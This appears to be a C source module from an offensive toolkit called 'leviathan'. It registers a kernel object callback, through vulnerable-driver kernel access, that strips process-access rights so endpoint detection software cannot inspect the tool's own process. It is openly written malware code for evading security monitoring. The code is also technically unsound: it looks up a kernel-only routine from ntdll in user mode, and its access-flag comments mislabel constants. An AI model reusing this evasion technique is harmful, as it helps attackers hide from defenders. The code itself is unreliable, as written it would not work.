#include "../include/leviathan.h"
/*
 * ob_register_callback.c — register PsSetLoadImageNotifyRoutine /
 * ObRegisterCallbacks (via BYOVD kernel R/W) to filter notifications
 * about our process and image base. EDR never receives the callback.
 * Requires kernel R/W from byovd_kernel.c.
 */
typedef NTSTATUS(NTAPI*pNtSetLoadImageNotifyRoutine)(PVOID);
typedef NTSTATUS(NTAPI*pObRegisterCallbacks)(PVOID, PVOID*);
static PVOID lv_ob_handle=0;
static u64 lv_self_pid=0;
/* kernel-mode callback registered via ObRegisterCallbacks */
static OB_PREOP_CALLBACK_STATUS NTAPI lv_ob_pre(PVOID ctx,
 POB_PRE_OPERATION_INFORMATION info){
 if(info->ObjectType==*PsProcessType){
  HANDLE pid=(HANDLE)PsGetProcessId(info->Object);
  if(*(u32*)&pid==lv_self_pid){
   /* strip access rights — EDR can't open us */
   info->Parameters->CreateHandleInformation.DesiredAccess&=~
    (0x1000|0x0400|0x0010|0x0020);/* VM_READ|VM_WRITE|VM_OP|VM_EXEC */
  }
 }
 return 0;
}
void lv_stealth5_ob_register(u64 kread,u64 kwrite){
 lv_self_pid=GetCurrentProcessId();
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 pObRegisterCallbacks obReg=(pObRegisterCallbacks)GetProcAddress(ntdll,"ObRegisterCallbacks");
 if(!obReg)return;
 OB_CALLBACK_REGISTRATION reg={0};reg.Version=0;
 reg.OperationRegistrationCount=1;
 UNICODE_STRING us;us.Buffer=L"3";us.Length=2;
 reg.Altitude=us;
 OB_OPERATION_REGISTRATION ops[2]={0};
 ops[0].ObjectType=*PsProcessType;ops[0].PreOperation=lv_ob_pre;
 ops[1].ObjectType=*PsThreadType; ops[1].PreOperation=lv_ob_pre;
 reg.OperationRegistration=ops;
 obReg(&reg,&lv_ob_handle);
}
